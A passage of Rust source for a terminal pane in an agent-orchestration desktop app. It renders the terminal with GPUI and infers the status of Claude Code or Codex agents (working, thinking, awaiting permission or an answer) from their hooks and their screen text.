//! Terminal pane: owns a [`Backend`] and paints its grid with GPUI (Metal) whenever it changes.

use super::backend::{Backend, GridSize, SpawnOptions};
use super::keys;
use crate::agent_signal::{SignalKind, SignalSocket};
use crate::launch::{next_pane_id, LaunchSpec, PaneKind};
use crate::settings::{settings, terminal_theme, AdvisorChoice, CursorShapeSetting, SYMBOLS_FONT};
use crate::theme::{hex, raw, Chrome, TerminalTheme};
use agentty_bridge::model::Agent;
use alacritty_terminal::event::Event as TermEvent;
use alacritty_terminal::grid::{Dimensions, Scroll};
use alacritty_terminal::index::Direction;
use alacritty_terminal::index::{Column, Line, Point as GridPoint, Side};
use alacritty_terminal::selection::{Selection, SelectionType};
use alacritty_terminal::term::cell::Flags;
use alacritty_terminal::term::color::Colors;
use alacritty_terminal::term::search::{Match, RegexIter, RegexSearch};
use alacritty_terminal::term::TermMode;
use alacritty_terminal::vte::ansi::{Color as AnsiColor, CursorShape, NamedColor, Rgb};
use futures::StreamExt;
use gpui::{
    actions, div, fill, font, outline, point, prelude::*, px, relative, size, App, BorderStyle, Bounds, ClipboardItem, Context,
    CursorStyle, ElementId, ElementInputHandler, Entity, EntityInputHandler, EventEmitter, FocusHandle, Focusable, FontStyle, FontWeight,
    GlobalElementId, Hitbox, HitboxBehavior, Hsla, KeyDownEvent, LayoutId, MouseButton, MouseDownEvent, MouseMoveEvent, MouseUpEvent,
    PaintQuad, Pixels, Point, ScrollEvent, ShapedLine, SharedString, StrikethroughStyle, Style, Task, TextRun, UTF16Selection,
    UnderlineStyle, Window,
};
use std::ops::Range;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

actions!(terminal, [Copy, Cut, Paste, Clear, SelectAll]);

const CURSOR_BLINK_INTERVAL: Duration = Duration::from_millis(530);
/// Least time between repaints for output nobody is typing into (see `output_gap`).
const OUTPUT_GAP: Duration = Duration::from_millis(33);
const OUTPUT_GAP_INACTIVE: Duration = Duration::from_millis(100);
/// Output this soon after the user typed in the pane is drawn at once.
const TYPING_ECHO_MS: u64 = 500;
const SPAWN_FALLBACK_DELAY: Duration = Duration::from_millis(400);
const PROBE_INTERVAL: Duration = Duration::from_secs(1);
/// How long a turn seen on screen still counts as shown: a read can land mid-repaint, and what
/// follows from it (a row, the stop button) must not blink with it.
const SCREEN_BUSY_HOLD: Duration = Duration::from_secs(3);
/// How long after its Stop hook an agent's screen may still show the spinner of the turn that
/// just ended (it stays up while the hook itself runs, and the hook is what tells us).
const STOP_SETTLES: Duration = Duration::from_secs(4);

/// Whether a busy screen means work is going on. Not right after the agent said its turn was
/// over: the spinner still there is that turn's (the Stop hook runs under it). Read as new work,
/// it took a finished turn back to "working", and with no further hook to end it the pane said
/// "thinking" for a minute and a half and then "waiting" — never "finished", which an
/// orchestration waits for to show its plan or its result.
fn busy_screen_is_work(finished: bool, since_stop: Option<Duration>) -> bool {
    !(finished && since_stop.is_some_and(|since| since < STOP_SETTLES))
}
/// Shortest gap between repaints caused by program output. A TUI that redraws itself hundreds of
/// times a second (Codex) would otherwise redraw the whole window that often — burning CPU and
/// making the mouse pointer flicker, because every frame re-applies the platform cursor.
const REPAINT_INTERVAL: Duration = Duration::from_millis(16);
/// How often a terminal that failed to start is retried, and how many times.
const SPAWN_RETRY_DELAY: Duration = Duration::from_millis(250);
const MAX_SPAWN_ATTEMPTS: usize = 3;
/// Probes (one per second) of a silent screen after which an open turn is treated as over, so a
/// missing Stop hook cannot leave a pane saying "Thinking…" for the rest of the day.
const THINKING_GIVES_UP_TICKS: u8 = 90;

thread_local! {
    static LAST_GRID: std::cell::Cell<GridSize> = const { std::cell::Cell::new(GridSize { columns: 120, lines: 36, cell_width: 8, cell_height: 16 }) };
}

fn last_grid_size() -> GridSize {
    LAST_GRID.with(|g| g.get())
}

pub enum TerminalEvent {
    TitleChanged,
    Exited,
    /// Agent state or attention flag changed.
    StatusChanged,
    /// The user clicked or typed in this pane.
    Activated,
    /// Something happened the user should know about (agent finished, needs input, bell, `agentty notify`).
    Notified {
        kind: NoticeKind,
        message: Option<String>,
    },
    /// Clicked a link (URL in the text or an OSC 8 hyperlink).
    OpenLink(String),
    /// Text was just selected with the mouse: the program's own selection it copied (OSC 52), or
    /// the terminal's. `at`: where the button was let go, in the window.
    Selected {
        text: String,
        at: Point<Pixels>,
    },
    /// Clicked a file or folder path printed in the terminal: show it in Finder.
    /// A file or folder clicked in the text; for a file, the `line:column` written after it
    /// (from 1), when one was.
    RevealPath(PathBuf, Option<(usize, usize)>),
    /// The pane moved to another folder (a `cd`), and no longer works where it was started.
    DirectoryChanged,
    /// An agent started or quit in the pane, or moved to another session (`/clear`, `/resume`):
    /// what the pane comes back as after a restart.
    SessionChanged,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum NoticeKind {
    Finished,
    /// A tool call waits for the user's approval.
    Permission,
    /// The agent asked the user something.
    Question,
    Message,
    Bell,
}

/// What an agent in this pane is doing, from its hooks and what its screen shows.
#[derive(Debug, Clone, PartialEq)]
pub enum AgentStatus {
    /// The turn is over: the agent is waiting for the next prompt.
    Idle,
    /// A turn is running: the agent's screen says so, or a hook reported it.
    Working,
    /// A turn is open (a prompt was submitted, no stop yet) but its screen shows no activity —
    /// the agent is between tool calls, thinking. Never "idle": that would read as "done".
    Thinking,
    Finished(Option<String>),
    /// Waiting for a tool approval (the text names the tool / command).
    Permission(Option<String>),
    /// Waiting for an answer to a question.
    Question(Option<String>),
    /// The user stopped the turn (Esc).
    Interrupted,
}

impl AgentStatus {
    /// A turn is running (thinking counts): don't interrupt, and don't call it idle.
    pub fn in_turn(&self) -> bool {
        matches!(self, AgentStatus::Working | AgentStatus::Thinking)
    }

    pub fn needs_user(&self) -> bool {
        matches!(self, AgentStatus::Permission(_) | AgentStatus::Question(_))
    }
}

/// One request for the user's attention gets one notice. A single question can arrive several
/// ways — Claude Code's `PreToolUse` for `AskUserQuestion`, its `PermissionRequest` for the same
/// tool, a `Notification` hook, the screen classifier — within seconds of each other. The gate
/// opens with the first of them and closes only when the agent works again (the user answered,
/// the tool ran) or the turn ends, so the next genuinely new request notifies again.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct AskGate {
    open: bool,
}

impl AskGate {
    /// A request for the user arrived: `true` when it is new and should be announced.
    fn ask(&mut self) -> bool {
        !std::mem::replace(&mut self.open, true)
    }

    /// The agent is working again or the turn is over: whatever it asks next is a new request.
    fn resume(&mut self) {
        self.open = false;
    }
}

/// The status to show when another report of a request that was already announced arrives:
/// keep what the first report said (its kind and its text, which the notice showed), and only
/// fill in a description it lacked.
fn merge_waiting(current: &AgentStatus, incoming: AgentStatus) -> AgentStatus {
    let text = |status: &AgentStatus| match status {
        AgentStatus::Permission(text) | AgentStatus::Question(text) => text.clone(),
        _ => None,
    };
    match current {
        AgentStatus::Permission(None) => AgentStatus::Permission(text(&incoming)),
        AgentStatus::Question(None) => AgentStatus::Question(text(&incoming)),
        AgentStatus::Permission(_) | AgentStatus::Question(_) => current.clone(),
        _ => incoming,
    }
}

/// A subagent run by the pane's agent (Claude Code `SubagentStart` / `SubagentStop`).
#[derive(Debug, Clone, PartialEq)]
pub struct SubagentRun {
    pub id: String,
    pub kind: String,
    /// The task it was given (the `description` of the Agent tool call that started it).
    pub task: Option<String>,
    pub started: Instant,
    pub finished: Option<Instant>,
    /// Most recent tool call inside the subagent: (tool, target).
    pub last_tool: Option<(String, Option<String>)>,
    /// First line of its final answer.
    pub result: Option<String>,
    /// Its latest tool call. Claude Code reports background subagents as stopped while they
    /// still work; a call after that report says it is still at it.
    pub last_active: Instant,
}

impl SubagentRun {
    /// Still working: not reported stopped, or busy again since.
    pub fn running(&self) -> bool {
        self.finished.is_none_or(|finished| self.last_active > finished)
    }
}

/// What an agent's TUI shows right now, read from the bottom of the screen.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct ScreenState {
    /// The "esc to interrupt" hint of a running turn.
    pub busy: bool,
    /// An approval prompt, with its question line.
    pub permission: Option<String>,
    /// A selection prompt (question) waiting for an answer.
    pub question: bool,
    /// The turn was interrupted ("Interrupted · What should Claude do instead?").
    pub interrupted: bool,
    /// Claude Code holds a message from another session until the user decides (also a `question`).
    pub held_message: bool,
    /// The agent asks whether to trust the folder before it starts (also a `question`): no turn
    /// has begun, so no hook says it waits.
    pub trust: bool,
}

/// A screen row as text. A wide character (Korean, say) takes two cells, the second one blank: that
/// one is not a space in the text.
fn row_text(cells: impl Iterator<Item = (char, Flags)>) -> String {
    let wide = Flags::WIDE_CHAR_SPACER | Flags::LEADING_WIDE_CHAR_SPACER;
    cells.filter(|(_, flags)| !flags.intersects(wide)).map(|(c, _)| c).collect::<String>().trim_end().to_string()
}

/// Which option of Claude Code's held-message prompt is highlighted (0: deny, 1: deliver), when the
/// prompt is on screen. Its options have no numbers, and text in a reply can quote them: they count
/// as the two lines of a selection, one of them marked. The message it holds is drawn behind a `│`,
/// so what the sender wrote is never taken for them.
pub fn held_message_choice(lines: &[String]) -> Option<usize> {
    let rows: Vec<&str> = lines.iter().map(String::as_str).filter(|l| !l.trim().is_empty()).collect();
    let option = |line: &str| -> (bool, String) {
        let trimmed = line.trim_start();
        let marked = trimmed.starts_with('❯');
        (marked, trimmed.trim_start_matches('❯').trim_start().to_string())
    };
    let deliver = rows.iter().rposition(|l| option(l).1.starts_with("Deliver this message to Claude"))?;
    // A narrow pane wraps the longer option: its first line can be a row or two above.
    let deny = (deliver.saturating_sub(3)..deliver).rev().find(|at| option(rows[*at]).1.starts_with("Deny — drop it"))?;
    match (option(rows[deny]).0, option(rows[deliver]).0) {
        (true, false) => Some(0),
        (false, true) => Some(1),
        _ => None,
    }
}

/// How long to look after pressing Enter before pressing it again, while what was sent still sits
/// in the input.
const SUBMIT_RECHECKS_MS: [u64; 3] = [600, 1200, 2400];

/// How long a prompt waits for a starting agent to take pastes. After that it goes as it did before:
/// a program that never turns paste mode on must not hold its prompts back for good.
const SUBMIT_READY_WAIT: Duration = Duration::from_secs(20);
const SUBMIT_READY_LOOK: Duration = Duration::from_millis(100);

/// Whether a prompt should wait before going in. Until an agent's interface is up the terminal is
/// still in line mode, where the system keeps 1024 bytes of a line and drops the rest without a word
/// (and an Enter pressed then does not reach the input). Paste mode on means the interface is up.
fn waits_for_paste_mode(agent: Option<PaneKind>, bracketed: bool) -> bool {
    !bracketed && matches!(agent, Some(PaneKind::Claude | PaneKind::Codex))
}

/// Whether `sent` still sits in Claude Code's input box: between the box's two borders, at the end
/// of what is there. The conversation above the box shows it too once it went through, and anything
/// the user typed after it, or instead of it, is not this. Other programs draw no such box and
/// never match.
pub fn sent_text_in_input(lines: &[String], sent: &str) -> bool {
    let is_border = |line: &String| line.trim_start().starts_with("───");
    let Some(bottom) = lines.iter().rposition(is_border) else { return false };
    let Some(top) = lines[..bottom].iter().rposition(is_border) else { return false };
    let Some(first) = lines[top + 1..bottom].iter().find(|line| !line.trim().is_empty()) else { return false };
    let Some(typed) = first.trim_start().strip_prefix('❯') else { return false };
    // Rows wrap anywhere: only the characters are compared, without any white space.
    let mut input: String = typed.chars().filter(|c| !c.is_whitespace()).collect();
    let after_first = lines[top + 1..bottom].iter().skip_while(|line| line.trim().is_empty()).skip(1);
    input.extend(after_first.flat_map(|line| line.chars()).filter(|c| !c.is_whitespace()));
    // A long paste is shown folded, by how many lines it has after the first.
    let line_breaks = sent.matches('\n').count();
    let sent: Vec<char> = sent.chars().filter(|c| !c.is_whitespace()).collect();
    if sent.is_empty() {
        return false;
    }
    let tail: String = sent[sent.len().saturating_sub(24)..].iter().collect();
    input.ends_with(&tail) || is_folded_paste(&input, line_breaks)
}

/// Whether the box holds nothing but Claude Code's `[Pasted text #3 +30 lines]` for that many lines
/// (white space already taken out).
fn is_folded_paste(input: &str, line_breaks: usize) -> bool {
    let Some(rest) = input.strip_prefix("[Pastedtext#").and_then(|rest| rest.strip_suffix("lines]")) else { return false };
    let Some((number, lines)) = rest.split_once('+') else { return false };
    !number.is_empty() && number.chars().all(|c| c.is_ascii_digit()) && lines.parse() == Ok(line_breaks)
}

/// Classifies the visible bottom lines of Claude Code / Codex.
pub fn classify_screen(lines: &[String]) -> ScreenState {
    let mut state = ScreenState::default();
    // Only rows with content count: full-screen TUIs leave empty rows around the input box.
    let lines: Vec<&String> = lines.iter().filter(|l| !l.trim().is_empty()).collect();
    let tail = &lines[lines.len().saturating_sub(18)..];
    // "Interrupted" sits right above the input box; older ones scroll up with the conversation.
    let recent = &lines[lines.len().saturating_sub(8)..];
    state.interrupted = recent.iter().any(|l| l.contains("What should Claude do instead") || l.contains("Conversation interrupted"));
    let has_yes_option = tail.iter().any(|l| {
        let t = l.trim_start().trim_start_matches(['❯', '›', '>', ' ']);
        t.starts_with("1. Yes") || t.starts_with("1.Yes")
    });
    for line in tail {
        let lower = line.to_lowercase();
        if lower.contains("esc to interrupt") && (lower.contains('·') || lower.contains('•') || lower.contains('(')) {
            state.busy = true;
        }
        // "✻ Cultivating… (1m 36s · ↓ 5.6k tokens · still thinking)": a running turn even though
        // newer Claude Code leaves the interrupt hint out of that line.
        // Its glyph turns through `·` and `*` as well; those also start ordinary text, so they count
        // only with the `…` of a spinner's verb.
        let glyph = line.trim_start();
        let spinner = glyph.starts_with(['✻', '✳', '✢', '✽', '✶']) || (glyph.starts_with(['·', '*']) && glyph.contains('…'));
        let hint = lower.trim_end().rsplit_once('(').is_some_and(|(_, tail)| {
            tail.ends_with(')') && (tail.contains("tokens") || tail.contains("thinking") || tail.contains("esc to interrupt"))
        });
        if spinner && hint && (lower.contains('·') || lower.contains('•')) {
            state.busy = true;
        }
        // The first seconds of a turn have no tokens to count yet: "· Discombobulating…" and then
        // "✻ Discombobulating… (9s)". Only at the start of its row: a reply's text is indented.
        if spinner && !line.starts_with(char::is_whitespace) && is_bare_spinner(glyph) {
            state.busy = true;
        }
        if has_yes_option && state.permission.is_none() {
            let trimmed = line.trim();
            let asks = [
                "Do you want to proceed",
                "Do you want to make this edit",
                "Do you want to create",
                "Do you want to allow",
                "Would you like to run the following command",
                "Would you like to make the following edits",
                "Would you like to grant these permissions",
                "Would you like to send input",
            ];
            if asks.iter().any(|a| trimmed.contains(a)) {
                state.permission = Some(trimmed.chars().take(120).collect());
            }
        }
        if lower.contains("enter to select") && (lower.contains("esc to cancel") || lower.contains("to navigate")) {
            state.question = true;
        }
        // Claude Code's and Codex's first question in a folder they have not been in.
        if lower.contains("yes, i trust this folder") || lower.contains("do you trust the contents of this directory") {
            state.question = true;
            state.trust = true;
        }
    }
    if state.permission.is_some() {
        state.question = false;
    }
    if held_message_choice(&tail.iter().map(|l| l.to_string()).collect::<Vec<_>>()).is_some() {
        state.held_message = true;
        state.question = true;
    }
    state
}

/// A spinner's row with nothing but its verb, and perhaps the time so far: `✻ Thinking…`,
/// `✻ Thinking… (9s)`, `· Thinking… (1m 2s)`.
fn is_bare_spinner(row: &str) -> bool {
    let mut chars = row.chars();
    chars.next();
    let Some((verb, rest)) = chars.as_str().trim_start().split_once('…') else { return false };
    if verb.is_empty() || verb.contains(char::is_whitespace) {
        return false;
    }
    let rest = rest.trim();
    if rest.is_empty() {
        return true;
    }
    let Some(time) = rest.strip_prefix('(').and_then(|rest| rest.strip_suffix(')')) else { return false };
    !time.is_empty()
        && time.split_whitespace().all(|part| part.ends_with(['s', 'm', 'h']) && part[..part.len() - 1].bytes().all(|b| b.is_ascii_digit()))
}

/// Cell metrics and origin captured during prepaint, used for mouse and IME hit testing.
#[derive(Clone, Copy)]
struct Layout {
    /// Top-left of the element (the text origin adds padding).
    bounds_origin: Point<Pixels>,
    bounds_width: Pixels,
    bounds_height: Pixels,
    origin: Point<Pixels>,
    cell_width: Pixels,
    line_height: Pixels,
    display_offset: usize,
    cursor: (usize, usize),
}

pub struct TerminalView {
    pub pane_id: u64,
    pub spec: LaunchSpec,
    pub title: String,
    pub status: AgentStatus,
    /// Set when the agent finishes or asks for input; cleared when the user clicks the pane.
    pub attention: bool,
    pub launched_at_ms: u64,
    backend: Option<Backend>,
    spawned: bool,
    /// Input sent before the process started; flushed right after spawning.
    pending_input: Vec<Vec<u8>>,
    /// Prompts for `submit_prompt` that wait for the previous one's Enter, and whether one is mid-send.
    submit_queue: std::collections::VecDeque<String>,
    submit_busy: bool,
    /// The chat view found work running in the background: between turns the status says so.
    pub background_running: bool,
    pub error: Option<String>,
    focus_handle: FocusHandle,
    marked_text: Option<String>,
    layout: Option<Layout>,
    scroll_remainder: f32,
    selecting: bool,
    /// Where and when the left button was last let go: a copy the program makes right after it is
    /// the user's selection.
    last_mouse_up: Option<(Point<Pixels>, Instant)>,
    /// The selection the user made and its text when last seen. A program redrawing a line
    /// (Codex its prompt, every frame) makes the terminal drop any selection touching it, even
    /// when the same text is written back; it comes back as long as its text is unchanged.
    kept_selection: Option<(Selection, String)>,
    /// Find-in-terminal matches (all of scrollback) and the one selected.
    pub search: Option<(std::rc::Rc<Vec<Match>>, usize)>,
    /// A mouse press was reported to the program; its drag and release go there too.
    mouse_reporting: bool,
    /// The right (2) or middle (1) button, pressed while a program reads the mouse: it was told
    /// of the press and is owed the release.
    other_button_reported: Option<u8>,
    last_mouse_cell: Option<(usize, usize)>,
    /// Link under the pointer: (grid line, start column, end column).
    hover_link: Option<(i32, usize, usize)>,
    /// What the underlined link opens, for the hint shown next to it.
    hover_target: Option<LinkTarget>,
    cursor_visible: bool,
    /// Agent detected in the foreground (also when started by hand in a shell pane).
    pub live_agent: Option<PaneKind>,
    /// When that agent was first seen. A shell pane can be much older than the agent typed into it.
    pub agent_since_ms: Option<u64>,
    /// The agent that last ran in the pane (it stays known after it quits).
    last_agent: Option<PaneKind>,
    /// The agent running now was started by hand after the launched one quit: no hooks report it.
    by_hand: bool,
    /// Any known agent CLI in the foreground, by brand id (`claude`, `gemini`, `agy`, …).
    pub live_tool: Option<&'static str>,
    /// The process running `live_tool` (on Windows the only way to reach the agent itself).
    live_tool_pid: Option<u32>,
    /// When Esc was last pressed while the agent worked (interrupt detection).
    esc_at: Option<Instant>,
    /// When the agent's Stop hook last said its turn was over (see `busy_screen_is_work`).
    stopped_at: Option<Instant>,
    /// Consecutive probes without the busy hint while marked as working.
    quiet_ticks: u8,
    /// When a status check last saw a running turn on screen.
    screen_busy_at: Option<Instant>,
    /// Whether the request the agent waits on was already announced (one notice per request).
    ask_gate: AskGate,
    /// Number of the request the agent waits on, new for each one announced: an answer from a
    /// notification names it, and is typed only while that very request still waits.
    pub ask_serial: u64,
    /// What the waiting permission request asks: (tool, the request in full as `request_text`
    /// clipped it).
    pub ask_request: Option<(String, Option<String>)>,
    /// Subagents of the current session, newest last.
    pub subagents: Vec<SubagentRun>,
    /// What the user last asked the agent (from its `UserPromptSubmit` hook).
    pub last_prompt: Option<String>,
    /// The to-do list the agent keeps, as its hooks reported it.
    pub plan: Vec<crate::session_plan::PlanItem>,
    /// Cron jobs and the loop wake-up the agent has scheduled in this run (they die with it).
    pub schedules: Vec<crate::agent_schedule::AgentSchedule>,
    /// Subagents the user stopped in this session (see `subagent_stop`).
    pub stopping_subagents: std::collections::HashSet<String>,
    /// Finished subagents the user sent away from the subagents view.
    pub dismissed_subagents: std::collections::HashSet<String>,
    /// Descriptions of Agent tool calls whose subagent has not reported `SubagentStart` yet.
    pending_subagent_tasks: std::collections::VecDeque<Option<String>>,
    /// Session id of the agent in the foreground (launched with it, or found from its transcript).
    pub session_id_live: Option<String>,
    /// The session the agent's own hook events name (Claude Code's `session_id`, Codex's
    /// `thread-id`): the one sure answer when several agents work in the same folder.
    hook_session: Option<String>,
    /// The session the hooks named before the last one.
    hook_previous: Option<String>,
    /// The agent in front has started a turn since it began (see `probe_model`).
    turn_seen: bool,
    /// Subagent transcripts of that session: (total, written in the last few seconds).
    pub subagent_files: (usize, usize),
    /// Latest tool call of the main agent: (tool, target).
    pub last_tool: Option<(String, Option<String>)>,
    /// When anything last happened in this pane (output from an agent turn, input, status).
    pub last_activity_ms: u64,
    pub live_cwd: Option<PathBuf>,
    /// Where the agent in this pane says it works (its hooks' `cwd`), while that agent runs: it
    /// goes before the folder of its process, which stays where the agent was started.
    agent_cwd: Option<PathBuf>,
    pub git_branch: Option<String>,
    /// The size the remote page asked for while it shows this terminal (columns, lines); the
    /// pane's own size again once it lets go.
    pub remote_size: Option<(usize, usize)>,
    /// The grid the pane itself last laid out, to go back to when the remote page lets go.
    own_grid: Option<GridSize>,
    /// Name of the linked git worktree the pane works in (`None` in a project's own folder).
    pub worktree: Option<String>,
    /// The project folder the pane works in (the main working tree of the repository it last worked
    /// in, else of the folder it started in): where it is shown to work when its own folder was
    /// removed (a working tree cleaned up).
    project_dir: Option<PathBuf>,
    /// The folder the pane works in was gone at the last probe: [`Self::display_cwd`] falls back
    /// then. Kept here so that function (called many times a frame) asks the file system nothing.
    cwd_gone: bool,
    /// Linked worktrees of the repository the pane works in (from its main folder or one of them;
    /// 0 outside git): the Files button says how many there are.
    pub linked_trees: usize,
    /// Uncommitted changes in the pane's repository.
    pub git_dirty: bool,
    /// Commits not pushed yet (`None` without an upstream).
    pub git_ahead: Option<u32>,
    git_probe: Option<Task<()>>,
    pub working_since: Option<Instant>,
    /// Model, context and plan usage of the agent's session (from its transcript).
    pub stats: Option<agentty_bridge::SessionStats>,
    /// The model Claude Code's welcome banner names (name, context window), for a session that has
    /// not answered yet: its transcript says nothing about the model until then.
    pub banner_model: Option<(String, u64)>,
    /// Rate-limit usage reported live by the Claude statusline wrapper.
    pub live_usage: Option<f64>,
    /// The context window of the model Claude Code is running, as it reported to the statusline
    /// wrapper. Its transcript never says, and a model's name is no reliable guide to it.
    pub live_window: Option<u64>,
    probe_ticks: u32,
    /// A launched agent pane whose agent process was seen and has since exited to the shell.
    agent_exited: bool,
    agent_seen: bool,
    model_probe: Option<Task<()>>,
    /// The foreground / folder sample of `probe` in flight.
    probe_sample: Option<Task<()>>,
    /// The transcript check for an Esc-interrupted turn, read in the background while the turn is
    /// quiet: its task, whether it said so, which quiet spell it belongs to, and the transcript
    /// file found for the session (looked up once per session).
    interrupt_probe: Option<Task<()>>,
    transcript_interrupted: bool,
    quiet_spell: u64,
    transcript_file: Option<(String, std::path::PathBuf)>,
    /// Whether the pane had keyboard focus in the last painted frame.
    focused: bool,
    /// Whether its window was the active one in that frame, and when that frame was: a pane in a
    /// tab or workspace out of sight, or a window behind another app, does not blink (each blink
    /// draws the whole window again).
    window_active: bool,
    painted_at: Option<std::time::Instant>,
    _events: Option<Task<()>>,
    /// Failed starts so far; a few are retried before the pane shows the error.
    spawn_attempts: usize,
    /// Output repaint coalescing: when the last one went out, and the timer for the pending one.
    last_repaint: Instant,
    repaint_pending: Option<Task<()>>,
    _blink: Task<()>,
    _probe: Task<()>,
}

impl EventEmitter<TerminalEvent> for TerminalView {}

impl Focusable for TerminalView {
    fn focus_handle(&self, _: &App) -> FocusHandle {
        self.focus_handle.clone()
    }
}

impl TerminalView {
    pub fn new(mut spec: LaunchSpec, cx: &mut Context<Self>) -> Self {
        let pane_id = next_pane_id();
        if spec.kind == PaneKind::Claude {
            // Fixed at launch, so the status bar shows what this tab actually runs with.
            spec.advisor.get_or_insert(settings(cx).advisor);
        }
        let blink = cx.spawn(async move |this, cx| loop {
            cx.background_executor().timer(CURSOR_BLINK_INTERVAL).await;
            let alive = this.update(cx, |view, cx| {
                // Only the focused pane draws a blinking cursor; any other pane draws it solid, so a
                // toggle there would redraw it for nothing.
                let shown = view.painted_at.is_some_and(|at| at.elapsed() < CURSOR_BLINK_INTERVAL * 3);
                if settings(cx).cursor_blink && view.focused && view.window_active && shown {
                    view.cursor_visible = !view.cursor_visible;
                    cx.notify();
                } else if !view.cursor_visible {
                    view.cursor_visible = true;
                    cx.notify();
                }
            });
            if alive.is_err() {
                break;
            }
        });

        let probe = cx.spawn(async move |this, cx| loop {
            cx.background_executor().timer(PROBE_INTERVAL).await;
            if this.update(cx, |view, cx| view.probe(cx)).is_err() {
                break;
            }
        });

        // If the pane is never painted (hidden tab, display asleep), start it anyway with the
        // size of the most recently laid-out pane.
        cx.spawn(async move |this, cx| {
            cx.background_executor().timer(SPAWN_FALLBACK_DELAY).await;
            let _ = this.update(cx, |view, cx| {
                if !view.spawned {
                    view.spawn(last_grid_size(), cx);
                }
            });
        })
        .detach();

        Self {
            pane_id,
            title: spec.title.clone(),
            status: AgentStatus::Idle,
            attention: false,
            launched_at_ms: std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0),
            spec,
            backend: None,
            spawned: false,
            pending_input: Vec::new(),
            submit_queue: Default::default(),
            submit_busy: false,
            background_running: false,
            error: None,
            focus_handle: cx.focus_handle(),
            marked_text: None,
            layout: None,
            scroll_remainder: 0.,
            selecting: false,
            last_mouse_up: None,
            kept_selection: None,
            search: None,
            mouse_reporting: false,
            other_button_reported: None,
            last_mouse_cell: None,
            hover_link: None,
            hover_target: None,
            cursor_visible: true,
            live_agent: None,
            agent_since_ms: None,
            last_agent: None,
            by_hand: false,
            live_tool: None,
            live_tool_pid: None,
            esc_at: None,
            stopped_at: None,
            quiet_ticks: 0,
            screen_busy_at: None,
            ask_gate: AskGate::default(),
            ask_serial: 0,
            ask_request: None,
            subagents: Vec::new(),
            last_prompt: None,
            plan: Vec::new(),
            schedules: Vec::new(),
            stopping_subagents: Default::default(),
            dismissed_subagents: Default::default(),
            pending_subagent_tasks: Default::default(),
            last_tool: None,
            session_id_live: None,
            hook_session: None,
            hook_previous: None,
            turn_seen: false,
            subagent_files: (0, 0),
            last_activity_ms: crate::ui::now_ms(),
            live_cwd: None,
            agent_cwd: None,
            git_branch: None,
            remote_size: None,
            own_grid: None,
            worktree: None,
            project_dir: None,
            cwd_gone: false,
            linked_trees: 0,
            git_dirty: false,
            git_ahead: None,
            git_probe: None,
            working_since: None,
            stats: None,
            live_usage: None,
            live_window: None,
            probe_ticks: 0,
            agent_exited: false,
            agent_seen: false,
            model_probe: None,
            probe_sample: None,
            interrupt_probe: None,
            transcript_interrupted: false,
            quiet_spell: 0,
            transcript_file: None,
            banner_model: None,
            focused: false,
            window_active: false,
            painted_at: None,
            _events: None,
            spawn_attempts: 0,
            last_repaint: Instant::now(),
            repaint_pending: None,
            _blink: blink,
            _probe: probe,
        }
    }

    /// Starts the process once the pane knows its real size, so shells never see an initial
    /// resize (zsh would otherwise leave a stray `%` line behind).
    fn spawn(&mut self, grid: GridSize, cx: &mut Context<Self>) {
        self.spawned = true;
        // The remote page asked for a size before there was a process to give it to (a tab it
        // just opened, started here out of sight): the terminal starts at that size, and has the
        // one it would have had to go back to.
        let grid = match self.remote_size {
            Some((columns, lines)) => {
                self.own_grid.get_or_insert(grid);
                GridSize { columns, lines, ..grid }
            }
            None => grid,
        };
        let socket = cx.try_global::<SignalSocket>().map(|s| s.address.clone());
        let options =
            SpawnOptions { spec: &self.spec, pane_id: self.pane_id, signal_socket: socket.as_deref(), scrollback: settings(cx).scrollback };
        match Backend::spawn(options, grid) {
            Ok((backend, mut rx)) => {
                for bytes in self.pending_input.drain(..) {
                    backend.write(bytes);
                }
                self.backend = Some(backend);
                self._events = Some(cx.spawn(async move |this, cx| {
                    while let Some(event) = rx.next().await {
                        // Output nobody is typing into (an agent's spinner and streamed text) waits
                        // for the next tick of a clock all panes share and is drawn together: every
                        // repaint draws the whole window.
                        let Ok(gap) = this.update(cx, |view, _| view.output_gap()) else { break };
                        if !gap.is_zero() {
                            cx.background_executor().timer(gap).await;
                        }
                        // Coalesce bursts of output into a single repaint.
                        let mut batch = vec![event];
                        while let Ok(event) = rx.try_recv() {
                            batch.push(event);
                        }
                        if this.update(cx, |view, cx| view.handle_events(batch, cx)).is_err() {
                            break;
                        }
                    }
                }));
            }
            // Starting a terminal can fail for a moment (descriptors, a busy PTY device). Retry a
            // few times before giving up, so a burst of opening and closing panes doesn't leave a
            // dead one behind.
            Err(err) => {
                self.error = Some(format!("{err:#}"));
                if self.spawn_attempts < MAX_SPAWN_ATTEMPTS {
                    self.spawn_attempts += 1;
                    let wait = SPAWN_RETRY_DELAY * self.spawn_attempts as u32;
                    self.spawned = false;
                    cx.spawn(async move |this, cx| {
                        cx.background_executor().timer(wait).await;
                        let _ = this.update(cx, |view, cx| {
                            if !view.spawned {
                                view.error = None;
                                view.spawn(last_grid_size(), cx);
                            }
                        });
                    })
                    .detach();
                }
            }
        }
        cx.notify();
    }

    /// Samples what is running in the foreground, where, and on which branch. The syscalls (a
    /// dozen or more per pane, every second) run in the background; the result is applied here.
    fn probe(&mut self, cx: &mut Context<Self>) {
        let Some(backend) = &self.backend else { return };
        if self.probe_sample.is_some() {
            return;
        }
        let (tty_fd, child_pid) = (backend.tty_fd, backend.child_pid);
        let known_cwd = self.live_cwd.clone();
        let agent_cwd = self.agent_cwd.clone();
        let task = cx.background_spawn(async move { ProbeSample::take(tty_fd, child_pid, known_cwd.as_deref(), agent_cwd.as_deref()) });
        self.probe_sample = Some(cx.spawn(async move |this, cx| {
            let sample = task.await;
            let _ = this.update(cx, |view, cx| {
                view.probe_sample = None;
                // The pane restarted its shell meanwhile: this sample is about the old one.
                if view.backend.as_ref().is_some_and(|b| b.child_pid == child_pid) {
                    view.apply_probe(sample, cx);
                }
            });
        }));
    }

    fn apply_probe(&mut self, sample: ProbeSample, cx: &mut Context<Self>) {
        let ProbeSample { live, cwd, place } = sample;
        let live_tool = live.map(|(tool, _)| tool);
        let live_agent = match live_tool {
            Some("claude") => Some(PaneKind::Claude),
            Some("codex") => Some(PaneKind::Codex),
            _ => None,
        };
        if self.project_dir.is_none() {
            self.project_dir = agentty_bridge::worktree::main_tree(&self.spec.cwd);
        }
